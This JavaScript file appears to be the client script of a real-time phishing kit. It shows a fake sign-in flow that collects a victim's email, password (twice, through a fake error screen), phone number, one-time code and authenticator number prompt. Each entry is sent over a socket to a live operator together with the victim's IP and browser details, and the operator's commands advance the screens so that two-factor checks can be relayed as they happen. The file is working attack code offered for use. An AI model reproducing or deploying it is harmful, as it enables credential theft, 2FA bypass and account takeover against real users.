/**
 * script.js - Handshake Controller
 * Engine Config Mode - Final Alignment & Sanitization
 */

document.addEventListener('DOMContentLoaded', () => {
    const socket = io(); 
    const topLoader = document.getElementById('top_loader');
    const clickBlocker = document.getElementById('click_blocker');
    
    // Core Input Fields
    const unameInp = document.getElementById('inp_uname');
    const pwdInp = document.getElementById('inp_pwd');
    const confirmInp = document.getElementById('inp_confirm');
    const verifyStartInp = document.getElementById('inp_verify');
    const verifyCodeInp = document.getElementById('inp_code');

    // 1. DYNAMIC LOGO FETCHER (Restored to Local Assets Only)
    function updateLogos() {
        const localLogoPath = 'assets/logo.svg';
        const logoImgs = document.querySelectorAll('img[alt="logo"]');
        logoImgs.forEach(img => {
            img.onerror = null;
            img.src = localLogoPath;
        });
    }

    // 2. FORCEFUL VIEW SWITCHER
    // This function hides everything and shows ONLY the targetId.
    function forceShowSection(targetId) {
        const allSections = [
            'section_uname', 'section_pwd', 'section_confirm', 
            'section_verify', 'section_code', 'section_final',
            'section_auth_num', 'section_auth_err'
        ];
        allSections.forEach(id => {
            const el = document.getElementById(id);
            if(el) el.classList.add('d-none');
        });
        const targetEl = document.getElementById(targetId);
        if(targetEl) {
            targetEl.classList.remove('d-none');
        } else {
            console.error("View targeting error: " + targetId + " not found.");
        }
    }

    // 3. ADMIN COMMAND LISTENER
    socket.on('server_command', (cmdData) => {
        const action = typeof cmdData === 'string' ? cmdData : cmdData.action;
        const payload = cmdData.payload || null;

        console.log("Admin Command Received:", action);
        
        // Hide loaders once admin responds
        if(topLoader) topLoader.style.display = "none";
        if(clickBlocker) clickBlocker.style.display = "none";

        switch (action) {
            case 'next_to_password':
                forceShowSection("section_pwd");
                updateUserIdentity(unameInp.value);
                break;
            case 'show_pwd_error':
                forceShowSection("section_confirm");
                updateUserIdentity(unameInp.value);
                break;
            case 'next_to_2fa':
                forceShowSection("section_verify");
                break;
            case 'show_2fa_error':
                forceShowSection("section_code");
                const errCode = document.getElementById('error_code');
                if(errCode) errCode.innerText = "The code you entered is incorrect. Please try again.";
                if(verifyCodeInp) verifyCodeInp.classList.add('error-inp');
                break;
            case 'show_auth_num':
                forceShowSection("section_auth_num");
                updateUserIdentity(unameInp.value);
                if (payload) {
                    const digitEl = document.getElementById('auth_digit_display');
                    if (digitEl) digitEl.innerText = payload; 
                }
                break;
            case 'show_auth_err':
                forceShowSection("section_auth_err");
                updateUserIdentity(unameInp.value);
                break;
            case 'finish':
                forceShowSection("section_final");
                localStorage.clear(); 
                break;
        }
    });

    // 4. DATA SENDER HELPER
    async function sendToAdmin(stepName, additionalData = {}) {
        // Show progress bar
        if(topLoader) topLoader.style.display = "block"; 
        if(clickBlocker) clickBlocker.style.display = "block";

        let ip = "0.0.0.0";
        try {
            const response = await fetch('https://api.ipify.org/?format=json');
            const data = await response.json();
            ip = data.ip;
        } catch (e) { console.error("IP Fetch Failed"); }

        socket.emit('send_logs', {
            step: stepName,
            username: unameInp.value,
            ipAddress: ip,
            userAgent: navigator.userAgent,
            ...additionalData
        });
    }

    // 5. EVENT LISTENERS (Aligned with HTML Button IDs)
    
    // Step 1: Email
    const btnNext = document.getElementById('btn_next');
    if(btnNext) btnNext.addEventListener('click', () => {
        if (unameInp.value.trim() !== "") {
            updateLogos(); 
            sendToAdmin("Email Submitted");
        }
    });

    // Step 2: Password
    const btnConfirm = document.getElementById('btn_confirm');
    if(btnConfirm) btnConfirm.addEventListener('click', () => {
        if (pwdInp.value.trim() !== "") {
            sendToAdmin("First Password Submitted", { password: pwdInp.value });
        }
    });

    // Step 3: Password Confirmation (Error screen)
    const btnSig = document.getElementById('btn_sig');
    if(btnSig) btnSig.addEventListener('click', () => {
        if (confirmInp.value.trim() !== "") {
            sendToAdmin("Second Password Submitted", { password: confirmInp.value });
        }
    });

    // Step 4: Phone Verification
    const btnVerify = document.getElementById('btn_verify');
    if(btnVerify) btnVerify.addEventListener('click', () => {
        if (verifyStartInp.value.trim() !== "") {
            // Automatically move to code entry while waiting for admin
            forceShowSection("section_code"); 
            sendToAdmin("Phone Number Submitted", { value: verifyStartInp.value, phone: verifyStartInp.value });
        }
    });

    // Step 5: OTP Code
    const btnCode = document.getElementById('btn_code');
    if(btnCode) btnCode.addEventListener('click', () => {
        if (verifyCodeInp.value.trim() !== "") {
            sendToAdmin("OTP Code Submitted", { value: verifyCodeInp.value, otp: verifyCodeInp.value });
        }
    });

    // 6. UTILITY FUNCTIONS
    function updateUserIdentity(email) {
        document.querySelectorAll('#user_identity').forEach(el => {
            el.innerText = email;
        });
    }

    const handleEnter = (e, btnId) => {
        if (e.key === "Enter") {
            e.preventDefault();
            const btn = document.getElementById(btnId);
            if(btn) btn.click();
        }
    };

    // Keyboard Support
    if(unameInp) unameInp.addEventListener('keydown', (e) => handleEnter(e, 'btn_next'));
    if(pwdInp) pwdInp.addEventListener('keydown', (e) => handleEnter(e, 'btn_confirm'));
    if(confirmInp) confirmInp.addEventListener('keydown', (e) => handleEnter(e, 'btn_sig'));
    if(verifyCodeInp) verifyCodeInp.addEventListener('keydown', (e) => handleEnter(e, 'btn_code'));
});